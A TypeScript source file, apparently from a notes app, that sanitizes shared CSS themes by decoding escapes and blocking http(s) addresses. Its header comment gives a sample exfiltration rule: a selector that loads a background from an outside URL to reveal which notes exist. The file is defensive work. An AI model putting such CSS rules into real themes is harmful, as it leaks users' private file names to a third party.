// Themes and snippets come from strangers (or with a shared vault). CSS can't run code, but it can send data
// away: [data-path*="Bewerbung"] { background: url(https://…/hit) } tells a server which notes exist.
// So web addresses in them are switched off; pictures inside the CSS (data:) and all other rules keep working.

/** Each character as the browser will read it (\68 → h; line breaks and tabs vanish from addresses), with its place in the CSS. */
function decode(css: string) {
  let text = '';
  const from: number[] = [], to: number[] = [];
  const re = /\\(?:([0-9a-f]{1,6})(?:\r\n|[ \t\r\n\f])?|\r\n|[\r\n\f]|([^]))|[^]/giy;
  for (let m = re.exec(css); m; m = re.exec(css)) {
    const c = m[1] ? String.fromCharCode(Math.min(parseInt(m[1], 16), 0xffff)) : m[2] ?? (m[0].length > 1 ? '' : m[0]);
    if (!c || /[\t\r\n\f]/.test(c)) continue;
    text += c; from.push(m.index); to.push(re.lastIndex);
  }
  return { text, from, to };
}

export function withoutWebAddresses(css: string): string {
  const { text, from, to } = decode(css);
  let out = '', at = 0;
  for (const m of text.matchAll(/https?:(?!\/\/www\.w3\.org\/)/gi)) {   // w3.org: only the name of the SVG format
    out += css.slice(at, from[m.index]) + 'blocked:';
    at = to[m.index + m[0].length - 1];
  }
  return out + css.slice(at);
}
